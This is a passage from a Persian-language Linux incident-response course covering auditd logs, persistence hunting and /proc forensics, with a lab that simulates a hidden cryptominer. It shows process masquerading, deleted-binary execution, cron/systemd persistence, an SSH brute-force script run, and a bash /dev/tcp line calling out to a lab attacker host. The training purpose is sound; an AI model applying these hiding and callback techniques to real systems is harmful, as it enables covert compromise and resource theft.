echo '*/15 * * * * root /usr/bin/true # base02-demo' > /etc/cron.d/base02-demo
( crontab -l -u deploy 2>/dev/null; echo '@reboot /usr/bin/true # base02-demo' ) | crontab -u deploy -
```

خروجی enable:

```text
Created symlink /etc/systemd/system/multi-user.target.wants/base02-demo.service → /etc/systemd/system/base02-demo.service.
```

**آنچه auditd ثبت کرد**

برای هر key یک دستور جدا بزنید:

```bash
# SRV-LNX01, root shell
ausearch -k base02_persist -ts today -i
ausearch -k base02_cron -ts today -i
```

نمونهٔ event نوشتن فایل unit:

```text
----
type=PROCTITLE msg=audit(12/09/26 17:52:10.676:33840) : proctitle=-bash
type=PATH msg=audit(12/09/26 17:52:10.676:33840) : item=1 name=/etc/systemd/system/base02-demo.service inode=5742596 dev=fe:00 mode=file,644 ouid=root ogid=root rdev=00:00 nametype=CREATE cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=PATH msg=audit(12/09/26 17:52:10.676:33840) : item=0 name=/etc/systemd/system/ inode=182950 dev=fe:00 mode=dir,755 ouid=root ogid=root rdev=00:00 nametype=PARENT cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=CWD msg=audit(12/09/26 17:52:10.676:33840) : cwd=/root
type=SYSCALL msg=audit(12/09/26 17:52:10.676:33840) : arch=x86_64 syscall=openat success=yes exit=3 a0=AT_FDCWD a1=0x55bf0f465d50 a2=O_WRONLY|O_CREAT|O_TRUNC a3=0x1b6 items=2 ppid=1731 pid=1745 auid=sysadmin uid=root gid=root euid=root suid=root fsuid=root egid=root sgid=root fsgid=root tty=pts1 ses=3 comm=bash exe=/usr/bin/bash key=base02_persist
```

- ‏**syscall=openat a2=O_WRONLY|O_CREAT|O_TRUNC** : باز کردن فایل برای نوشتن، ساختن اگر نیست، خالی کردن اگر هست.
  همان چیزی که `cat > file` انجام می‌دهد.
- ‏**PATH item=1 nametype=CREATE** : فایل جدید ساخته شد. اگر از قبل بود، NORMAL می‌دیدید.
- ‏**comm=bash** : نوشتن را خود shell انجام داد، نه cat.
  ‏redirect در shell انجام می‌شود.
- ‏**محتوای فایل در audit نیست** : auditd می‌گوید چه کسی، کی و کدام فایل.
  نمی‌گوید چه چیزی نوشته شد.
  محتوا را FIM با `report_changes` یا خواندن خود فایل می‌دهد.

برای `systemctl enable` یک event دیگر با `comm=systemctl` و یک PATH برای symlink در `multi-user.target.wants` با `nametype=CREATE` می‌بینید.

نمونهٔ event نوشتن crontab مربوط به deploy:

```text
----
type=PROCTITLE msg=audit(12/09/26 17:52:31.684:33871) : proctitle=crontab -u deploy -
type=PATH msg=audit(12/09/26 17:52:31.684:33871) : item=3 name=crontabs/deploy inode=591144 dev=fe:00 mode=file,600 ouid=deploy ogid=crontab rdev=00:00 nametype=CREATE cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=PATH msg=audit(12/09/26 17:52:31.684:33871) : item=2 name=crontabs/tmp.V2MH3T inode=591144 dev=fe:00 mode=file,600 ouid=deploy ogid=crontab rdev=00:00 nametype=DELETE cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=CWD msg=audit(12/09/26 17:52:31.684:33871) : cwd=/var/spool/cron
type=SYSCALL msg=audit(12/09/26 17:52:31.684:33871) : arch=x86_64 syscall=rename success=yes exit=0 a0=0x556b66b4c1c0 a1=0x7ffc3b345a20 a2=0x0 a3=0xffffffff items=4 ppid=1745 pid=1760 auid=sysadmin uid=root gid=root euid=root suid=root fsuid=root egid=crontab sgid=crontab fsgid=crontab tty=pts1 ses=3 comm=crontab exe=/usr/bin/crontab key=base02_cron
```

- ‏**syscall=rename** : crontab اول یک فایل موقت می‌سازد و بعد آن را به اسم نهایی rename می‌کند.
- ‏**name=crontabs/deploy** : مسیر نسبی است.
  مسیر کامل را از CWD (`/var/spool/cron`) بسازید.
  هر rule یا query که روی مسیر کامل `/var/spool/cron/crontabs/` match کند، این event را از دست می‌دهد.
- ‏**egid=crontab** : binary مربوط به crontab در Debian با setgid گروه crontab اجرا می‌شود.

در syslog هم این خط را دارید:

```text
2026-12-09T17:52:31.688262+00:00 srv-lnx01 crontab[1760]: (root) REPLACE (deploy)
```

یعنی root، crontab مربوط به deploy را جایگزین کرد.
‏auditd اضافه می‌کند که پشت این root در واقع sysadmin با session 3 بود.

**پیدا کردن، مثل یک hunter**

فرض کنید نمی‌دانید چه چیزی ساخته شده.
اول serviceهای enabled و running:

```bash
# SRV-LNX01, root shell
systemctl list-unit-files --type=service --state=enabled --no-pager
systemctl list-units --type=service --state=running --no-pager
```

خروجی (کوتاه‌شده):

```text
UNIT FILE                          STATE   PRESET
apparmor.service                   enabled enabled
auditd.service                     enabled enabled
base02-demo.service                enabled enabled
cron.service                       enabled enabled
rsyslog.service                    enabled enabled
ssh.service                        disabled enabled
wazuh-agent.service                enabled enabled
```

- ‏**ssh.service disabled** : در Ubuntu 24.04 به خاطر socket activation این طبیعی است.
  ‏`ssh.socket` را در `--type=socket` می‌بینید.
- ‏**PRESET** : پیش‌فرض توزیع. روی Ubuntu تقریباً همه enabled است، پس این ستون کمکی نمی‌کند.

بعد هر unit مشکوک را باز کنید:

```bash
# SRV-LNX01, root shell
systemctl status base02-demo.service --no-pager
systemctl cat base02-demo.service
dpkg-query -S /etc/systemd/system/base02-demo.service
```

```text
● base02-demo.service - BASE-02 demo service (harmless)
     Loaded: loaded (/etc/systemd/system/base02-demo.service; enabled; preset: enabled)
     Active: active (running) since Wed 2026-12-09 17:52:10 UTC; 4min 12s ago
   Main PID: 1771 (sleep)
      Tasks: 1 (limit: 2274)
     Memory: 224.0K (peak: 512.0K)
        CPU: 2ms
     CGroup: /system.slice/base02-demo.service
             └─1771 /usr/bin/sleep infinity

Dec 09 17:52:10 srv-lnx01 systemd[1]: Started base02-demo.service - BASE-02 demo service (harmless).
dpkg-query: no path found matching pattern /etc/systemd/system/base02-demo.service
```

- ‏**Loaded: (/etc/systemd/system/...)** : مسیر فایل. هر چیزی در `/etc/systemd/system` که بستهٔ صاحب ندارد، کار یک انسان است: admin یا مهاجم.
- ‏**Active: since** : زمان شروع. با timeline مقایسه کنید.
- ‏**CGroup** : همهٔ processهای این service.
  این قوی‌ترین داده است: processی که اسمش را عوض کرده هم این‌جا زیر service خودش دیده می‌شود.
- خط journal آخر : زمان دقیق Started.

‏cronها:

```bash
# SRV-LNX01, root shell
ls -la /etc/cron.d/ /var/spool/cron/crontabs/
for u in $(cut -d: -f1 /etc/passwd); do crontab -l -u "$u" 2>/dev/null | grep -v '^#' | sed "s/^/$u: /"; done
grep -h -v '^#' /etc/crontab /etc/cron.d/* | grep -v '^$'
```

```text
deploy: @reboot /usr/bin/true # base02-demo
*/15 * * * * root /usr/bin/true # base02-demo
```

خروجی کامل‌تر sweep با اسکریپت فصل:

```bash
# SRV-LNX01, root shell
bash BASE-02-hunt-persistence.sh --days 2 | tee /root/ir/srv-lnx01-persistence-20261209.txt | grep -E '^\[(HIGH|MED)\]'
```

```text
[MED] unit : /etc/systemd/system/base02-demo.service (no package, changed 2026-12-09 17:52:10) ExecStart=/usr/bin/sleep infinity
[MED] cron : /etc/cron.d/base02-demo not owned by a package (changed 2026-12-09 17:52:10)
[MED] crontab : /var/spool/cron/crontabs/deploy (user deploy, changed 2026-12-09 17:52:31): @reboot /usr/bin/true # base02-demo;
[MED] sudoers : /etc/sudoers.d/90-deploy: deploy ALL=(ALL) NOPASSWD: ALL
```

چرا MED و نه HIGH؟
چون unit فایل بی‌صاحب است ولی binary آن (`/usr/bin/sleep`) مال بستهٔ coreutils است و هیچ نشانهٔ مشکوکی در ExecStart نیست.
اسکریپت فقط وقتی HIGH می‌دهد که خود binary هم بی‌صاحب باشد، در مسیر قابل نوشتن باشد، یا ExecStart نشانه‌هایی مثل curl، base64 یا `/dev/tcp/` داشته باشد.
در سناریوی بخش 4 فرقش را می‌بینید.

‏sudoers مربوط به deploy هم MED است.
این خودش یک finding برای گزارش client است.

### 3.7 مرحله 6 : کالبدشکافی یک process از داخل /proc

هدف : یک process بی‌خطر را با همان ترفندهای miner اجرا کنید و با /proc حقیقتش را دربیاورید.

**ساختن (با deploy از SSH)**

```bash
# SRV-LNX01, deploy shell (SSH session)
cp /usr/bin/sleep /tmp/.demo-upd
( bash -c 'exec -a "[kworker/0:3]" /tmp/.demo-upd 3600' > /dev/null 2>&1 & )
sleep 1; rm /tmp/.demo-upd
```

- ‏**exec -a NAME** : در bash، argv[0] برنامهٔ اجراشده را NAME می‌گذارد.
- ‏**rm بعد از اجرا** : فایل از دیسک پاک می‌شود ولی process زنده می‌ماند.
- ‏**`( ... & )`** : process در یک subshell در پس‌زمینه اجرا می‌شود و subshell بلافاصله بسته می‌شود.
  پس PPID آن 1 می‌شود و به shell مربوط به deploy وصل نیست.

**دیدن با ps**

```bash
# SRV-LNX01, root shell
ps -eo user,pid,ppid,pcpu,vsz,rss,stat,lstart,comm,args | grep -F 'kworker/0:3' | grep -v grep
```

```text
deploy    2987     1  0.0   3136  2000 S    Wed Dec  9 18:01:42 2026 .demo-upd       [kworker/0:3] 3600
```

حتی قبل از /proc سه نشانه دارید:
یک «kernel thread» با user برابر deploy، با VSZ و RSS غیر صفر، و با comm متفاوت از argv[0].

**کالبدشکافی**

```bash
# SRV-LNX01, root shell
P=2987
ls -l /proc/$P/exe /proc/$P/cwd
cat /proc/$P/comm
tr '\0' ' ' < /proc/$P/cmdline; echo
grep -E '^(Name|State|PPid|Uid|Gid)' /proc/$P/status
cat /proc/$P/loginuid; echo; cat /proc/$P/sessionid; echo
ls -l /proc/$P/fd
cat /proc/$P/cgroup
```

```text
lrwxrwxrwx 1 deploy deploy 0 Dec  9 18:01 /proc/2987/cwd -> /home/deploy
lrwxrwxrwx 1 deploy deploy 0 Dec  9 18:01 /proc/2987/exe -> /tmp/.demo-upd (deleted)
.demo-upd
[kworker/0:3] 3600
Name:	.demo-upd
State:	S (sleeping)
PPid:	1
Uid:	1001	1001	1001	1001
Gid:	1001	1001	1001	1001
1001
7
total 0
lr-x------ 1 deploy deploy 64 Dec  9 18:01 0 -> /dev/null
l-wx------ 1 deploy deploy 64 Dec  9 18:01 1 -> /dev/null
l-wx------ 1 deploy deploy 64 Dec  9 18:01 2 -> /dev/null
0::/user.slice/user-1001.slice/session-7.scope
```

فیلد به فیلد:

- ‏**exe -> /tmp/.demo-upd (deleted)** : فایل اجرایی در /tmp بود، اسمش با نقطه شروع می‌شد (مخفی)، و حالا پاک شده.
  سه نشانهٔ قوی در یک خط.
- ‏**comm=.demo-upd** : اسم واقعی فایل. ‏exec -a فقط argv را عوض کرد، نه comm.
- ‏**cmdline** : `[kworker/0:3] 3600`. ‏kernel thread واقعی argument ندارد.
- ‏**Uid: 1001 x4** : real، effective، saved و filesystem UID. همه deploy.
- ‏**loginuid 1001 و sessionid 7** : این process از login مربوط به deploy در session 7 آمده.
  با `ausearch --session 7 -i` همهٔ کارهای آن session را می‌بینید.
- ‏**fd** : فقط /dev/null. فایل یا socket بازی ندارد.
- ‏**cgroup** : `session-7.scope`. یعنی process داخل session تعاملی کاربر است، نه یک service.
  حتی بعد از اینکه PPID به 1 تغییر کرد، cgroup جای اصلی‌اش را نشان می‌دهد.

**بازیابی binary و مقایسه**

```bash
# SRV-LNX01, root shell
mkdir -p /root/ir && chmod 700 /root/ir
cp /proc/2987/exe /root/ir/pid2987.exe.bin
sha256sum /root/ir/pid2987.exe.bin /usr/bin/sleep
```

```text
8ac215ec4c1ce4a9c23a10cd3e5898d60419bdfab1ac7444d6bdd1690701de24  /root/ir/pid2987.exe.bin
8ac215ec4c1ce4a9c23a10cd3e5898d60419bdfab1ac7444d6bdd1690701de24  /usr/bin/sleep
```

‏hash برابر است: این همان sleep است با اسم دیگر.
در یک حادثهٔ واقعی hash را در threat intel جست‌وجو می‌کنید، و اگر ناشناخته بود فایل را برای تحلیل به محیط ایزوله می‌برید (فصل‌های malware analysis با REMnux و FLARE-VM).

**همان کار با اسکریپت فصل**

```bash
# SRV-LNX01, root shell
bash BASE-02-proc-triage.sh
bash BASE-02-proc-triage.sh -p 2987 --collect /root/ir/srv-lnx01-20261209
```

خروجی حالت scan:

```text
PID     PPID   USER       CPU%   COMM             FLAGS                        EXE | ARGV0 | UNIT
2987    1      deploy     0.0    .demo-upd        FAKE_KTHREAD DELETED_EXE TMP_EXE /tmp/.demo-upd (deleted) | [kworker/0:3] | session-7.scope
```

‏`--collect` قبل از هر اقدامی exe، cmdline، environ، maps، status، fd، cgroup و خروجی ss را با یک manifest از SHA-256 کپی می‌کند.
**داده‌های حساس** : environ و cmdline می‌توانند رمز، token یا دادهٔ client داشته باشند.
پوشهٔ evidence را رمزنگاری‌شده و با دسترسی محدود نگه دارید و جزو دادهٔ client حساب کنید.

**در auditd**

```bash
# SRV-LNX01, root shell
ausearch -x /tmp/.demo-upd -i
```

```text
----
type=PROCTITLE msg=audit(12/09/26 18:01:42.876:35604) : proctitle=[kworker/0:3] 3600
type=PATH msg=audit(12/09/26 18:01:42.876:35604) : item=1 name=/lib64/ld-linux-x86-64.so.2 inode=42 dev=fe:00 mode=file,755 ouid=root ogid=root rdev=00:00 nametype=NORMAL cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=PATH msg=audit(12/09/26 18:01:42.876:35604) : item=0 name=/tmp/.demo-upd inode=2813 dev=fe:00 mode=file,755 ouid=deploy ogid=deploy rdev=00:00 nametype=NORMAL cap_fp=none cap_fi=none cap_fe=0 cap_fver=0 cap_frootid=0
type=CWD msg=audit(12/09/26 18:01:42.876:35604) : cwd=/home/deploy
type=EXECVE msg=audit(12/09/26 18:01:42.876:35604) : argc=2 a0=[kworker/0:3] a1=3600
type=SYSCALL msg=audit(12/09/26 18:01:42.876:35604) : arch=x86_64 syscall=execve success=yes exit=0 a0=0x55aac7eca740 a1=0x55aac7eca060 a2=0x55aac7ec81f0 a3=0x8 items=2 ppid=1 pid=2987 auid=deploy uid=deploy gid=deploy euid=deploy suid=deploy fsuid=deploy egid=deploy sgid=deploy fsgid=deploy tty=(none) ses=7 comm=.demo-upd exe=/tmp/.demo-upd key=base02_exec
```

نکتهٔ مهم:
در این event اسم جعلی در EXECVE و PROCTITLE هست، ولی SYSCALL حقیقت را می‌گوید.
‏`exe=/tmp/.demo-upd` مسیر واقعی فایل است و `comm` اسم واقعی فایل.
‏argv[0] را برنامه انتخاب می‌کند، exe را kernel.
آیتم دوم PATH همان loader است (`ld-linux`) که kernel برای هر برنامهٔ dynamic باز می‌کند. آن را نادیده بگیرید.
‏Wazuh روی این event rule 100204 را می‌زند (argv[0] شبیه kernel thread) و قبلش 100201 (اجرا از /tmp).

### 3.8 پاک‌سازی

```bash
# SRV-LNX01, root shell
pkill -f 'kworker/0:3'
systemctl disable --now base02-demo.service
rm -f /etc/systemd/system/base02-demo.service /etc/cron.d/base02-demo
systemctl daemon-reload
crontab -l -u deploy | grep -v 'base02-demo' | crontab -u deploy -
crontab -l -u deploy
```

‏`pkill -f` روی cmdline match می‌کند، پس الگوی `kworker/0:3` فقط همین process را می‌گیرد.
‏kernel threadهای واقعی cmdline خالی دارند و با `-f` match نمی‌شوند.
ولی `pkill kworker` بدون `-f` روی اسم match می‌کند و تلاش می‌کند kernel threadها را هم signal کند.
این کار را نکنید.

‏ruleهای auditd و تنظیمات Wazuh را نگه دارید، چون بخش 4 به آن‌ها نیاز دارد.

## 4. سناریوی عملی : CPU بالا روی SRV-LNX01

### 4.1 صورت مسئله

‏ticket از تیم برنامه، ساعت 10:05 به وقت تهران (2026-12-10 06:35 UTC):
«‏SRV-LNX01 از صبح کند است.
‏deploy امروز سه برابر همیشه طول کشید.
‏monitoring می‌گوید CPU از حدود 06:50 تهران یکسره 50% است.
ما چیزی عوض نکرده‌ایم.»

اطلاعات محیط:

- ‏**سرور** : SRV-LNX01، آدرس 10.10.10.30، Ubuntu Server 24.04، دو vCPU.
- ‏**دسترسی شما** : SSH با حساب sysadmin و sudo.
- ‏**telemetry** : auditd با ruleهای `BASE-02/BASE-02-audit.rules`، Wazuh agent با `BASE-02/BASE-02-wazuh-agent-linux.xml` و ruleهای `BASE-02/BASE-02-wazuh-rules.xml`، همه از بخش 3.
- ‏**وضعیت SOC** : alertهای شب گذشته را کسی triage نکرده.

### 4.2 خواسته‌ها

1. ‏process مصرف‌کنندهٔ CPU را پیدا کنید و ثابت کنید چه چیزی است، بدون اینکه به اسمش اعتماد کنید.
2. قبل از هر اقدام، evidence زنده را جمع کنید.
3. همهٔ مکانیزم‌های persistence را پیدا کنید، نه فقط اولی را.
4. بگویید مهاجم چطور وارد شد، با چه حسابی، از چه IP و چه ساعتی.
5. یک timeline با زمان UTC و تهران بسازید.
6. هر قدم را به technique در ATT&CK v20.1 وصل کنید.
7. ‏containment و eradication را به ترتیب درست انجام دهید و تمیز شدن را ثابت کنید.
8. بگویید کدام alert باید این حادثه را زودتر گرفته باشد.

قبل از خواندن راه‌حل، lab را آماده کنید و خودتان حل کنید.

### 4.3 آماده‌سازی lab

‏**ایمنی** : این شبیه‌سازی هیچ کد mining ندارد.
‏`BASE-02/BASE-02-simulate-miner.sh` فقط یک حلقهٔ bash است که یک هستهٔ CPU را مشغول می‌کند و با همان ترفندهای miner واقعی پنهان و ماندگار می‌شود.
از اینترنت چیزی دانلود نمی‌کند و بعد از `--hours` ساعت (پیش‌فرض 8) خودش متوقف می‌شود.
قبل از اجرا متن اسکریپت را بخوانید.
اجرای کدی که نخوانده‌اید، روی هر ماشینی، عادت بدی است.

‏**malware واقعی** : اگر خواستید با نمونهٔ واقعی تمرین کنید، فقط در شبکهٔ تحلیل ایزوله، با snapshot، بدون اتصال به اینترنت و بدون shared folder با host.
این فصل به نمونهٔ واقعی نیاز ندارد.

‏**1. snapshot بگیرید**

از SRV-LNX01 در hypervisor یک snapshot با اسم `before-base02-scenario` بگیرید.

**2. یک pool جعلی روی attacker راه بیندازید**

```bash
# attacker 10.10.99.5, normal user shell (Kali; ncat comes from the ncat package)
ncat -lkv 3333 | tee ~/pool-capture.txt
```

- ‏**-l** : گوش دادن.
- ‏**-k** : بعد از بسته شدن اتصال، باز هم گوش بده.
- ‏**-v** : اتصال‌ها را روی stderr گزارش کن.

اگر به‌جای ncat نسخهٔ OpenBSD از netcat را دارید، `nc -lk 3333` همین کار را می‌کند.

‏**3. brute force و نفوذ را اجرا کنید**

```bash
# attacker 10.10.99.5, normal user shell
bash BASE-02-ssh-bruteforce-sim.sh --target 10.10.10.30
# about 6 minutes later, log in with the password found and install the simulation
ssh deploy@10.10.10.30 'sudo bash -s -- --install' < BASE-02-simulate-miner.sh
```

‏`bash -s` اسکریپت را از stdin می‌خواند.
پس اسکریپت هیچ‌وقت روی دیسک سرور ذخیره نمی‌شود.
مهاجم‌های واقعی هم همین کار را می‌کنند، معمولاً با `curl ... | bash`.

خروجی:

```text
[*] BASE-02 lab simulation: installing (expires in 8 h, pool 10.10.99.5:3333)
Created symlink /etc/systemd/system/multi-user.target.wants/systemd-network-check.service → /etc/systemd/system/systemd-network-check.service.
[+] done. Clean up with: bash BASE-02-simulate-miner.sh --cleanup   (or over SSH: sudo bash -s -- --cleanup < BASE-02-simulate-miner.sh)
```

**4. صبر کنید**

دست‌کم 15 دقیقه صبر کنید تا cron یک بار اجرا شود و Wazuh چند دور command را اجرا کند.
بعد فراموش کنید چه کار کردید و از 4.1 شروع کنید.

زمان‌ها و PIDهای راه‌حل زیر از سناریوی نمونه است.
در lab شما عددها فرق دارند، ولی شکل خروجی همین است.

### 4.4 راه‌حل

```mermaid
flowchart TD
    A["ticket: high CPU"] --> B["top / ps: who burns CPU?"]
    B --> C["/proc/PID: exe, cmdline, comm, fd, cgroup, loginuid"]
    C --> D["collect evidence before touching anything"]
    D --> E["cgroup -> systemd unit -> watchdog"]
    E --> F["hunt other persistence: cron, SSH keys, chattr"]
    F --> G["auditd: who wrote the unit? auid + ses"]
    G --> H["auth.log / journal: how did that user log in?"]
    H --> I["timeline + ATT&CK"]
    I --> J["contain access -> eradicate -> verify"]
```

#### قدم 0 : قواعد کار

- ‏process را kill نکنید و سرور را reboot نکنید.
  هر دو evidence زنده را از بین می‌برند: process، اتصال شبکه، فایل پاک‌شده‌ای که فقط از /proc قابل برگرداندن است.
- اول snapshot از وضعیت فعلی VM بگیرید.
  در محیط واقعی client، با صاحب سرور هماهنگ کنید. snapshot روی بعضی سرورها روی سرویس اثر دارد.
- مثل بخش 3، فرض این است که فایل‌های پوشهٔ `BASE-02/` در پوشهٔ جاری root روی SRV-LNX01 کپی شده‌اند.
- یک پوشهٔ evidence با دسترسی محدود بسازید:

```bash
# SRV-LNX01, root shell (sudo -i as sysadmin)
install -d -m 0700 /root/ir/srv-lnx01-20261210
```

‏**دادهٔ حساس** : هر چیزی که در این پوشه جمع می‌شود (environ، auth.log، crontab، کلیدها) دادهٔ client است.
بعد از جمع‌آوری آن را به سیستم تحلیل منتقل کنید، hash بگیرید و روی سرور نگه ندارید.

#### قدم 1 : چه کسی CPU را می‌خورد؟

```bash
# SRV-LNX01, root shell
uptime
top -b -n 1 -o %CPU | head -n 9
```

```text
 06:35:12 up 2 days,  3:12,  1 user,  load average: 1.04, 1.02, 1.00
top - 06:35:12 up 2 days,  3:12,  1 user,  load average: 1.04, 1.02, 1.00
Tasks: 131 total,   2 running, 129 sleeping,   0 stopped,   0 zombie
%Cpu(s): 50.2 us,  0.3 sy,  0.0 ni, 49.5 id,  0.0 wa,  0.0 hi,  0.0 si,  0.0 st
MiB Mem :   1967.4 total,    912.6 free,    402.3 used,    813.0 buff/cache
MiB Swap:   2048.0 total,   2048.0 free,      0.0 used.   1565.1 avail Mem

    PID USER      PR  NI    VIRT    RES    SHR S  %CPU  %MEM     TIME+ COMMAND
   4235 root      20   0    4480   3384   3072 R 100.0   0.2 196:16.40 kswapd0
```

- ‏**load average 1.0 روی دو vCPU** : یک thread که هیچ‌وقت نمی‌خوابد.
- ‏**%Cpu(s) 50.2 us** : CPU در user space مصرف می‌شود، نه در kernel (`sy`).
  ‏kswapd0 واقعی kernel thread است و مصرفش در `sy` دیده می‌شود، نه `us`.
- ‏**1 user** : این خود شما هستید.
  ‏uptime فقط sessionهایی را می‌شمارد که در utmp ثبت شده‌اند. sessionهای بدون terminal مثل `ssh host 'command'` در آن نیستند.
- ‏**COMMAND برابر kswapd0** : ‏top به‌طور پیش‌فرض comm را نشان می‌دهد.
  با `top -c` یا کلید `c` همان process با اسم `[kworker/1:2]` دیده می‌شود.
  یک process، دو اسم.
- ‏**free 912 MiB و swap صفر** : کمبود حافظه وجود ندارد. پس kswapd0 واقعی هیچ دلیلی برای کار کردن ندارد.

```bash
# SRV-LNX01, root shell
ps -eo pid,ppid,user,pcpu,etime,stat,comm,args --sort=-pcpu | head -n 3
ps -o pid,ppid,user,vsz,rss,stat,comm,args -p 60,4235
```

```text
    PID    PPID USER     %CPU     ELAPSED STAT COMMAND         COMMAND
   4235       1 root     99.8    03:16:17 R    kswapd0         [kworker/1:2]
   4230       1 root      0.0    03:16:18 Ss   systemd-network /bin/bash /usr/lib/systemd/systemd-network-check
    PID    PPID USER        VSZ   RSS STAT COMMAND         COMMAND
     60       2 root          0     0 S    kswapd0         [kswapd0]
   4235       1 root       4480  3384 R    kswapd0         [kworker/1:2]
```

مقایسهٔ دو kswapd0:

| ویژگی | PID 60 | PID 4235 |
|---|---|---|
| PPID | 2 (kthreadd) | 1 |
| ‏VSZ و RSS | 0 | دارد |
| args | ‏`[kswapd0]` که ps خودش داخل کروشه می‌گذارد، چون cmdline خالی است | ‏`[kworker/1:2]`، که با comm هم نمی‌خواند |
| ELAPSED | از boot | ‏03:16:17، یعنی شروع در 03:18:43 UTC |

‏PID 4230 هم جالب است.
‏comm آن `systemd-network` است، چون comm به 15 کاراکتر کوتاه می‌شود.
‏`Ss` یعنی session leader، که برای serviceهایی که systemd اجرا می‌کند طبیعی است.
هر دو تقریباً هم‌زمان شروع شده‌اند.

#### قدم 2 : ‏/proc حقیقت را می‌گوید

```bash
# SRV-LNX01, root shell
P=4235
ls -l /proc/$P/exe /proc/$P/cwd
cat /proc/$P/comm
tr '\0' ' ' < /proc/$P/cmdline; echo
grep -E '^(Name|State|PPid|Uid)' /proc/$P/status
cat /proc/$P/loginuid; echo; cat /proc/$P/sessionid; echo
cat /proc/$P/cgroup
ls -l /proc/$P/fd
ss -tnp | grep -F "pid=$P,"
```

```text
lrwxrwxrwx 1 root root 0 Dec 10 06:36 /proc/4235/cwd -> /
lrwxrwxrwx 1 root root 0 Dec 10 06:36 /proc/4235/exe -> /dev/shm/kswapd0 (deleted)
kswapd0
[kworker/1:2]
Name:	kswapd0
State:	R (running)
PPid:	1
Uid:	0	0	0	0
4294967295
4294967295
0::/system.slice/systemd-network-check.service
total 0
lr-x------ 1 root root 64 Dec 10 06:36 0 -> /var/tmp/.font-unix/.cfg
l-wx------ 1 root root 64 Dec 10 06:36 1 -> /dev/null
l-wx------ 1 root root 64 Dec 10 06:36 2 -> /dev/null
lrwx------ 1 root root 64 Dec 10 06:36 3 -> socket:[48817]
ESTAB 0      0        10.10.10.30:41822   10.10.99.5:3333  users:(("kswapd0",pid=4235,fd=3))
```

خط به خط:

- ‏**exe -> /dev/shm/kswapd0 (deleted)** : فایل اجرایی از /dev/shm اجرا شده و بعد پاک شده.
  ‏/dev/shm یک tmpfs در RAM است. هیچ برنامهٔ سالمی از آنجا اجرا نمی‌شود.
- ‏**cwd -> /** : پوشهٔ کاری serviceهای systemd به‌طور پیش‌فرض `/` است.
- ‏**comm برابر kswapd0 و cmdline برابر [kworker/1:2]** : اسم فایل kswapd0 بوده و argv[0] با `exec -a` عوض شده.
- ‏**loginuid و sessionid برابر 4294967295** : یعنی unset.
  این process از یک login نیامده. پدر اصلی‌اش systemd است.
  پس auid در auditd برای این process به مهاجم اشاره نمی‌کند. باید سراغ کسی برویم که unit را ساخت.
- ‏**cgroup** : این مهم‌ترین خط است.
  ‏process داخل `systemd-network-check.service` است، یعنی یک unit آن را اجرا کرده، حتی اگر PPID برابر 1 باشد.
- ‏**fd 0 -> /var/tmp/.font-unix/.cfg** : ورودی استاندارد process یک فایل است.
  یعنی این «برنامه» دستورهایش را از آن فایل می‌خواند. این رفتار interpreter است.
- ‏**fd 3 -> socket** و **ss** : یک اتصال TCP زنده به 10.10.99.5 روی پورت 3333.
  ‏3333 پورت رایج poolهای Stratum است، ولی هر پورتی ممکن است. به پورت اعتماد نکنید، به محتوا نگاه کنید (قدم 6).

```bash
# SRV-LNX01, root shell
sha256sum /proc/4235/exe /usr/bin/bash
awk '$6 ~ /^\//{print $6, $7}' /proc/4235/maps | sort -u
cat /proc/4235/fd/0
```

```text
bc5945feb8bd26203ebfafea5ce1878bb2e32cb8fb50ab7ae395cfb1e1aaaef1  /proc/4235/exe
bc5945feb8bd26203ebfafea5ce1878bb2e32cb8fb50ab7ae395cfb1e1aaaef1  /usr/bin/bash
/dev/shm/kswapd0 (deleted)
/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
/usr/lib/x86_64-linux-gnu/libc.so.6
/usr/lib/x86_64-linux-gnu/libtinfo.so.6.4
END=$(( $(< /var/tmp/.font-unix/.t) - $(printf '%(%s)T' -1) ))
{ exec 3<>/dev/tcp/10.10.99.5/3333; } 2>/dev/null && printf '%s\n' '{"id":1,"jsonrpc":"2.0","method":"login","params":{"login":"LAB-SIMULATION-NOT-A-WALLET","pass":"x","agent":"LAB-SIMULATION/0.0"}}' >&3 2>/dev/null
while [ "$SECONDS" -lt "$END" ]; do :; done
```

- ‏**hash برابر /usr/bin/bash** : «kswapd0» همان bash است با اسم دیگر.
  ‏hash بالا مال bash نسخهٔ 5.2.21 در Ubuntu 24.04 است. در lab شما با `sha256sum /usr/bin/bash` خودتان مقایسه کنید.
- ‏**libtinfo** : کتابخانه‌ای که bash به آن وابسته است. تأیید دیگر.
- ‏**/dev/tcp/10.10.99.5/3333** : این فایل واقعی نیست. خود bash آن را به یک اتصال TCP تبدیل می‌کند.
- ‏**login با فیلدهای login، pass و agent** : شکل JSON-RPC که miner‌های XMRig-مانند برای login به pool می‌فرستند.
- ‏**`while ... do :; done`** : یک حلقهٔ خالی، یعنی CPU burn.
  ‏miner واقعی به‌جای این حلقه hash محاسبه می‌کند، ولی از دید CPU و telemetry همین شکل است.

در یک حادثهٔ واقعی، miner معمولاً یک ELF مثل XMRig است و hash آن در threat intel شناخته شده است.
اینجا هم کار شما همان است: hash را از روی `/proc/PID/exe` بگیرید، چون فایل روی دیسک دیگر وجود ندارد.

**environment**

```bash
# SRV-LNX01, root shell
tr '\0' '\n' < /proc/4235/environ | grep -E '^(INVOCATION_ID|JOURNAL_STREAM|SYSTEMD_EXEC_PID|SUDO_[A-Z]+|SSH_CONNECTION)='
```

```text
INVOCATION_ID=7f3c1a9e2b6d4c0e9a51d8f2c4b7e630
JOURNAL_STREAM=8:48210
SYSTEMD_EXEC_PID=4230
```

‏systemd این متغیرها را به هر service می‌دهد و فرزندان service آن‌ها را به ارث می‌برند.
‏`SYSTEMD_EXEC_PID` به PID 4230 اشاره می‌کند، یعنی watchdog.
‏SUDO_USER و SSH_CONNECTION وجود ندارد، چون process از session مهاجم نیامده.
در محیط تست من (container بدون systemd) این سه متغیر را نتوانستم ببینم.
این بلوک را از رفتار مستند systemd نوشته‌ام. در lab خودتان چک کنید.

#### قدم 3 : evidence را قبل از هر اقدامی جمع کنید

```bash
# SRV-LNX01, root shell
bash BASE-02-proc-triage.sh -p 4235 --collect /root/ir/srv-lnx01-20261210
bash BASE-02-proc-triage.sh -p 4230 --collect /root/ir/srv-lnx01-20261210
